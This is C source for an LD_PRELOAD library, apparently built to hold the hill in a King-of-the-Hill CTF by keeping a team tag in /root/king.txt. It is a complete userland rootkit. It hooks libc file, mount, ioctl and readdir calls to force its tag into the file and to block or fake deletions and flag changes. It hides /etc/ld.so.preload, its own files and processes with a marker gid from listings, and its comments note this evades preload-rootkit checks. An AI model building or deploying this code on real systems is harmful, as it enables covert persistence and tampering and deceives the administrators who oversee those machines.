/* kingguard.so — KotH hill keeper for /root/king.txt (LD_PRELOAD, /etc/ld.so.preload).
 *
 *   gcc -O2 -shared -fPIC -o kingguard.so kingguard.c -ldl
 *
 * Loaded into every dynamically linked process on the box, so a competitor's
 * `echo x > /root/king.txt`, `chattr -i`, `rm`, `mv`, bind-mount trick, hardlink
 * and `python -c open(...)` all get funnelled through us:
 *
 *   write-open / O_TRUNC / truncate on king.txt -> tag is rewritten first, then a
 *                                                 READ-ONLY fd is returned (their
 *                                                 write fails with EBADF, content
 *                                                 is ours);
 *   unlink/rename/link/mount on king.txt        -> EPERM or a silent no-op;
 *   ioctl(FS_IOC_SETFLAGS)                     -> protection flags cannot be cleared;
 *   chmod/chown on king.txt                    -> ignored: mode and owner are
 *                                                 the organisers' business, we
 *                                                 only guarantee the content;
 *   /etc/ld.so.preload, this .so, the tag file  -> hidden from read/ls, writes EPERM;
 *   PIDs with gid == HIDDEN_GID                 -> invisible in /proc listings.
 *
 * Reads of king.txt are NOT faked: the real file is always ours, so the scoring
 * agent keeps seeing the true inode/mtime/content.
 *
 * Static binaries ignore all of this. That is why kingd is static, and why the
 * uninstaller is a static binary too.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <linux/fs.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#define KING_PATH "/root/king.txt"
#define PRELOAD "/etc/ld.so.preload"
#define FAKE_PRELOAD "/etc/kingguard.fake"
#define TAG_FILE "/etc/kingguard.tag"
#define TAG_FILE2 "/root/.kc/tag"
#define HIDDEN_GID 5005
#define MAX_TAG 200

static char g_king[PATH_MAX] = KING_PATH;
static char g_tag[MAX_TAG + 2];
static size_t g_taglen;
static char g_self[PATH_MAX];
static int g_ready;
static __thread int g_busy;

/* ---------------- raw syscalls (never re-enter our own hooks) ------------- */

static int raw_open(const char *p, int flags, mode_t mode)
{
	return (int)syscall(SYS_openat, AT_FDCWD, p, flags, mode);
}

static ssize_t raw_read(int fd, void *b, size_t n)
{
	return syscall(SYS_read, fd, b, n);
}

static ssize_t raw_write(int fd, const void *b, size_t n)
{
	return syscall(SYS_write, fd, b, n);
}

static int raw_close(int fd)
{
	return (int)syscall(SYS_close, fd);
}

static int raw_stat(const char *p, struct stat *st)
{
	return (int)syscall(SYS_newfstatat, AT_FDCWD, p, st, 0);
}

/* ---------------- helpers ---------------- */

static int resolve(const char *p, char *out)
{
	if (!p || !*p)
		return 0;
	char *r = realpath(p, out);
	if (r)
		return 1;
	snprintf(out, PATH_MAX, "%s", p);
	return 0;
}

/* does p name king.txt? (string compare after realpath, plus literal compare) */
static int is_king(const char *p)
{
	char buf[PATH_MAX];

	if (!p || !strstr(p, "king.txt"))
		return 0;
	if (!strcmp(p, KING_PATH) || !strcmp(p, g_king))
		return 1;
	resolve(p, buf);
	return !strcmp(buf, KING_PATH) || !strcmp(buf, g_king);
}

/* fd points at king.txt inode? */
static int fd_is_king(int fd)
{
	struct stat a, b;

	if (fd < 0)
		return 0;
	if (syscall(SYS_fstat, fd, &a) != 0)
		return 0;
	if (raw_stat(KING_PATH, &b) != 0)
		return 0;
	return a.st_dev == b.st_dev && a.st_ino == b.st_ino;
}

/* resolves to /etc/ld.so.preload itself (not to our library) */
static int is_preload(const char *p)
{
	char buf[PATH_MAX];

	if (!p)
		return 0;
	if (!strcmp(p, PRELOAD))
		return 1;
	if (!strstr(p, "ld.so.preload"))
		return 0;
	resolve(p, buf);
	return !strcmp(buf, PRELOAD);
}

static int is_secret(const char *p)
{
	char buf[PATH_MAX];

	if (!p || !*p)
		return 0;
	if (!strcmp(p, PRELOAD) || !strcmp(p, TAG_FILE) || !strcmp(p, FAKE_PRELOAD))
		return 1;
	if (g_self[0] && (!strcmp(p, g_self)))
		return 1;
	if (!strstr(p, "kingguard") && !strstr(p, "ld.so.preload"))
		return 0;
	resolve(p, buf);
	if (!strcmp(buf, PRELOAD) || !strcmp(buf, TAG_FILE) || !strcmp(buf, FAKE_PRELOAD))
		return 1;
	return g_self[0] && !strcmp(buf, g_self);
}

/* set/clear fs flags through raw syscalls */
static int king_flags(int set_immutable)
{
	int fd, fl;

	fd = raw_open(KING_PATH, O_RDONLY | O_CLOEXEC, 0);
	if (fd < 0)
		return -1;
	if (syscall(SYS_ioctl, fd, FS_IOC_GETFLAGS, &fl) != 0) {
		raw_close(fd);
		return -1;
	}
	if (set_immutable)
		fl |= FS_IMMUTABLE_FL | FS_APPEND_FL;
	else
		fl &= ~(FS_IMMUTABLE_FL | FS_APPEND_FL);
	syscall(SYS_ioctl, fd, FS_IOC_SETFLAGS, &fl);
	raw_close(fd);
	return 0;
}

/* Make king.txt hold our tag no matter who asked for a write handle. */
static int enforce_tag(void)
{
	int fd;
	size_t off = 0;

	/* Fail-safe: with no tag configured this library must never touch the
	 * hill. A default string here would silently overwrite the team name. */
	if (!g_taglen)
		return -1;

	king_flags(0);
	fd = raw_open(KING_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
	if (fd < 0) {
		king_flags(1);
		return -1;
	}
	while (off < g_taglen) {
		ssize_t w = raw_write(fd, g_tag + off, g_taglen - off);
		if (w <= 0)
			break;
		off += (size_t)w;
	}
	raw_write(fd, "\n", 1);
	syscall(SYS_fsync, fd);
	raw_close(fd);
	king_flags(1);
	return 0;
}

static void make_fake_preload(void)
{
	int fd = raw_open(FAKE_PRELOAD, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
	if (fd >= 0)
		raw_close(fd);
}

static const char *tag_paths[] = { TAG_FILE, TAG_FILE2, "/dev/shm/.kg.tag" };

static void load_tag(void)
{
	int fd = -1;
	ssize_t n;
	size_t i;

	/* The tag must come from the same place deploy.sh wrote it. Getting this
	 * wrong is silent and fatal: the library would happily rewrite the hill
	 * with its own default string. */
	for (i = 0; i < sizeof tag_paths / sizeof *tag_paths; i++) {
		fd = raw_open(tag_paths[i], O_RDONLY | O_CLOEXEC, 0);
		if (fd >= 0)
			break;
	}
	if (fd >= 0) {
		n = raw_read(fd, g_tag, MAX_TAG);
		raw_close(fd);
		if (n > 0) {
			g_tag[n] = 0;
			char *nl = strchr(g_tag, '\n');
			if (nl)
				*nl = 0;
		}
	}
	if (!g_tag[0]) {
		const char *env = getenv("KG_TAG");
		if (env && *env)
			snprintf(g_tag, sizeof g_tag, "%s", env);
		else
			return;		/* no tag configured: never rewrite the hill */
	}
	g_taglen = strlen(g_tag);
}

__attribute__((constructor)) static void kg_init(void)
{
	if (g_ready)
		return;
	g_ready = 1;

	Dl_info info;
	if (dladdr((void *)kg_init, &info) && info.dli_fname)
		resolve(info.dli_fname, g_self);

	resolve(KING_PATH, g_king);
	if (strcmp(g_king, KING_PATH))
		snprintf(g_king, sizeof g_king, "%s", KING_PATH);

	load_tag();
	make_fake_preload();
}

#define INIT() do { if (!g_ready) kg_init(); } while (0)

/* ---------------- open family ---------------- */

static int (*r_open)(const char *, int, ...);
static int (*r_open64)(const char *, int, ...);
static int (*r_openat)(int, const char *, int, ...);
static int (*r_openat64)(int, const char *, int, ...);
static FILE *(*r_fopen)(const char *, const char *);
static int (*r_unlink)(const char *);
static int (*r_unlinkat)(int, const char *, int);
static int (*r_rename)(const char *, const char *);
static int (*r_renameat)(int, const char *, int, const char *);
static int (*r_link)(const char *, const char *);
static int (*r_mount)(const char *, const char *, const char *, unsigned long, const void *);
static int (*r_truncate)(const char *, off_t);
static int (*r_chmod)(const char *, mode_t);
static int (*r_chown)(const char *, uid_t, gid_t);
static int (*r_ioctl)(int, unsigned long, ...);
static struct dirent *(*r_readdir)(DIR *);

#define RESOLVE(f, name) do { if (!(f)) (f) = dlsym(RTLD_NEXT, name); } while (0)

static int open_common(const char *path, int flags, mode_t mode,
		       int (*real)(const char *, int, ...), const char *name)
{
	INIT();
	if (is_king(path)) {
		enforce_tag();
		return real(path, O_RDONLY, 0);
	}
	if (is_secret(path)) {
		if (flags & (O_WRONLY | O_RDWR | O_CREAT)) {
			errno = EPERM;
			return -1;
		}
		/* ld.so.preload reads must look empty: that is exactly how tools
		 * check for a preload rootkit. */
		if (is_preload(path))
			return real(FAKE_PRELOAD, flags, mode);
	}
	RESOLVE(real, name);
	return real(path, flags, mode);
}

int open(const char *path, int flags, ...)
{
	mode_t mode = 0;
	if (flags & O_CREAT) {
		va_list ap;
		va_start(ap, flags);
		mode = va_arg(ap, mode_t);
		va_end(ap);
	}
	RESOLVE(r_open, "open");
	return open_common(path, flags, mode, r_open, "open");
}

int open64(const char *path, int flags, ...)
{
	mode_t mode = 0;
	if (flags & O_CREAT) {
		va_list ap;
		va_start(ap, flags);
		mode = va_arg(ap, mode_t);
		va_end(ap);
	}
	RESOLVE(r_open64, "open64");
	return open_common(path, flags, mode, r_open64, "open64");
}

static int openat_common(int dirfd, const char *path, int flags, mode_t mode,
			 int (*real)(int, const char *, int, ...), const char *name)
{
	INIT();
	if (is_king(path)) {
		enforce_tag();
		return real(dirfd, path, O_RDONLY, 0);
	}
	if (is_secret(path)) {
		if (flags & (O_WRONLY | O_RDWR | O_CREAT)) {
			errno = EPERM;
			return -1;
		}
	}
	RESOLVE(real, name);
	return real(dirfd, path, flags, mode);
}

int openat(int dirfd, const char *path, int flags, ...)
{
	mode_t mode = 0;
	if (flags & O_CREAT) {
		va_list ap;
		va_start(ap, flags);
		mode = va_arg(ap, mode_t);
		va_end(ap);
	}
	RESOLVE(r_openat, "openat");
	return openat_common(dirfd, path, flags, mode, r_openat, "openat");
}

int openat64(int dirfd, const char *path, int flags, ...)
{
	mode_t mode = 0;
	if (flags & O_CREAT) {
		va_list ap;
		va_start(ap, flags);
		mode = va_arg(ap, mode_t);
		va_end(ap);
	}
	RESOLVE(r_openat64, "openat64");
	return openat_common(dirfd, path, flags, mode, r_openat64, "openat64");
}

int creat(const char *path, mode_t mode)
{
	INIT();
	if (is_king(path)) {
		enforce_tag();
		RESOLVE(r_open, "open");
		return r_open(path, O_RDONLY, 0);
	}
	if (is_secret(path)) {
		errno = EPERM;	/* creat() is always a write */
		return -1;
	}
	RESOLVE(r_open, "open");
	return r_open(path, O_CREAT | O_WRONLY | O_TRUNC, mode);
}

int creat64(const char *path, mode_t mode)
{
	return creat(path, mode);
}

FILE *fopen(const char *path, const char *mode)
{
	INIT();
	if (is_king(path)) {
		enforce_tag();
		mode = "r";
	} else if (is_secret(path)) {
		if (is_preload(path))
			path = FAKE_PRELOAD;
		else if (!strchr(mode, 'r')) {
			errno = EPERM;
			return NULL;
		}
	}
	RESOLVE(r_fopen, "fopen");
	return r_fopen(path, mode);
}

FILE *fopen64(const char *path, const char *mode)
{
	return fopen(path, mode);
}

/* ---------------- destructive paths ---------------- */

int unlink(const char *path)
{
	INIT();
	if (is_king(path) || is_secret(path)) {
		errno = EPERM;
		return -1;
	}
	RESOLVE(r_unlink, "unlink");
	return r_unlink(path);
}

int unlinkat(int dirfd, const char *path, int flags)
{
	INIT();
	if (is_king(path) || is_secret(path)) {
		errno = EPERM;
		return -1;
	}
	RESOLVE(r_unlinkat, "unlinkat");
	return r_unlinkat(dirfd, path, flags);
}

int remove(const char *path)
{
	return unlink(path);
}

int rename(const char *from, const char *to)
{
	INIT();
	if (is_king(from) || is_king(to) || is_secret(from) || is_secret(to)) {
		errno = EPERM;
		return -1;
	}
	RESOLVE(r_rename, "rename");
	return r_rename(from, to);
}

int renameat(int fdirfd, const char *from, int tdirfd, const char *to)
{
	INIT();
	if (is_king(from) || is_king(to) || is_secret(from) || is_secret(to)) {
		errno = EPERM;
		return -1;
	}
	RESOLVE(r_renameat, "renameat");
	return r_renameat(fdirfd, from, tdirfd, to);
}

int renameat2(int fdirfd, const char *from, int tdirfd, const char *to, unsigned int flags)
{
	(void)flags;
	return renameat(fdirfd, from, tdirfd, to);
}

/* a hardlink to the king inode would give a second writable name for it */
int link(const char *from, const char *to)
{
	struct stat a, b;
	INIT();
	if (is_king(from) || is_king(to)) {
		errno = EPERM;
		return -1;
	}
	if (raw_stat(from, &a) == 0 && raw_stat(KING_PATH, &b) == 0 &&
	    a.st_dev == b.st_dev && a.st_ino == b.st_ino) {
		errno = EPERM;
		return -1;
	}
	RESOLVE(r_link, "link");
	return r_link(from, to);
}

int linkat(int fdirfd, const char *from, int tdirfd, const char *to, int flags)
{
	(void)fdirfd;
	(void)tdirfd;
	(void)flags;
	return link(from, to);
}

int truncate(const char *path, off_t len)
{
	(void)len;
	INIT();
	if (is_king(path) || is_secret(path)) {
		if (is_king(path))
			enforce_tag();
		errno = EPERM;
		return -1;
	}
	RESOLVE(r_truncate, "truncate");
	return r_truncate(path, len);
}

int truncate64(const char *path, off_t len)
{
	return truncate(path, len);
}

/* Mode and owner of the scored file are NOT ours to manage. Forcing 0644 here
 * would mask a real problem (an organisers' 0644 that a competitor turned into
 * 000) and, worse, would make us the ones who silently rewrite ACL-ish state on
 * a shared box. We only guarantee the content. */
int chmod(const char *path, mode_t mode)
{
	INIT();
	if (is_king(path)) {
		enforce_tag();		/* content, not mode */
		return 0;		/* report success, change nothing */
	} else if (is_secret(path)) {
		RESOLVE(r_chmod, "chmod");
		return r_chmod(path, mode);	/* unlisted, not un-chmodable */
	}
	RESOLVE(r_chmod, "chmod");
	return r_chmod(path, mode);
}

int fchmod(int fd, mode_t mode)
{
	INIT();
	if (fd_is_king(fd))
		return 0;		/* see chmod(): content only, mode untouched */
	(void)mode;		/* unused on this path */
	RESOLVE(r_chmod, "chmod");
	return (int)syscall(SYS_fchmod, fd, mode);
}

int fchmodat(int dirfd, const char *path, mode_t mode, int flags)
{
	(void)dirfd;
	(void)flags;
	return chmod(path, mode);
}

int chown(const char *path, uid_t uid, gid_t gid)
{
	INIT();
	if (is_king(path))
		return 0;		/* owner of the scored file is not ours to change */
	/* chown on our own files is allowed on purpose: root must be able to
	 * repair or hand over the kit without a static binary. */
	RESOLVE(r_chown, "chown");
	return r_chown(path, uid, gid);
}

int lchown(const char *path, uid_t uid, gid_t gid)
{
	return chown(path, uid, gid);
}

/* the "mount trick": bind a foreign king.txt over ours, or hide /root */
int mount(const char *src, const char *tgt, const char *fstype, unsigned long flags, const void *data)
{
	INIT();
	if ((src && (is_king(src) || !strcmp(src, "/root"))) ||
	    (tgt && (is_king(tgt) || !strcmp(tgt, "/root") || !strcmp(tgt, "/"))))
		return 0;	/* pretend success, change nothing */
	RESOLVE(r_mount, "mount");
	return r_mount(src, tgt, fstype, flags, data);
}

int umount2(const char *tgt, int flags)
{
	/* allow our own daemon and admin tools; block competitors' mount undo is
	 * pointless (they cannot mount in the first place), so pass through. */
	return (int)syscall(SYS_umount2, tgt, flags);
}

/* competitors clearing immutable/append on our file */
int ioctl(int fd, unsigned long req, ...)
{
	va_list ap;
	void *arg;

	va_start(ap, req);
	arg = va_arg(ap, void *);
	va_end(ap);

	INIT();
	if ((req == FS_IOC_SETFLAGS || req == FS_IOC32_SETFLAGS) && arg) {
		unsigned int *v = arg;
		if (fd_is_king(fd)) {
			*v |= FS_IMMUTABLE_FL | FS_APPEND_FL;
			return (int)syscall(SYS_ioctl, fd, req, v);
		}
	}
	RESOLVE(r_ioctl, "ioctl");
	return r_ioctl(fd, req, arg);
}

/* ---------------- hiding ---------------- */

static const char *dir_of(DIR *d)
{
	static __thread char buf[PATH_MAX];
	char link[64];
	int fd = dirfd(d);
	ssize_t n;

	snprintf(link, sizeof link, "/proc/self/fd/%d", fd);
	n = syscall(SYS_readlinkat, AT_FDCWD, link, buf, sizeof buf - 1);
	if (n <= 0)
		return NULL;
	buf[n] = 0;
	return buf;
}

static int should_hide(const char *dir, const char *name)
{
	INIT();
	if (!dir)
		return 0;
	/* hidden processes (gid marker) */
	if (!strncmp(dir, "/proc", 5) && name[0] >= '0' && name[0] <= '9') {
		char p[PATH_MAX];
		struct stat st;
		snprintf(p, sizeof p, "/proc/%s", name);
		if (syscall(SYS_newfstatat, AT_FDCWD, p, &st, 0) == 0 &&
		    st.st_gid == HIDDEN_GID)
			return 1;
		return 0;
	}
	if (!strcmp(dir, "/etc") &&
	    (!strcmp(name, "ld.so.preload") || !strcmp(name, "kingguard.tag") ||
	     !strcmp(name, "kingguard.fake") || !strcmp(name, "kingguard.tag.swp")))
		return 1;
	if (!strcmp(dir, "/lib") && !strcmp(name, "kingguard.so"))
		return 1;
	return 0;
}

struct dirent *readdir(DIR *d)
{
	struct dirent *e;
	const char *dir;
	int guard = g_busy;

	RESOLVE(r_readdir, "readdir");
	if (guard) {
		errno = 0;
		return r_readdir(d);
	}
	dir = dir_of(d);
	g_busy = 1;
	do {
		errno = 0;
		e = r_readdir(d);
	} while (e && should_hide(dir, e->d_name));
	g_busy = 0;
	return e;
}

struct dirent64 *readdir64(DIR *d)
{
	return (struct dirent64 *)readdir(d);
}
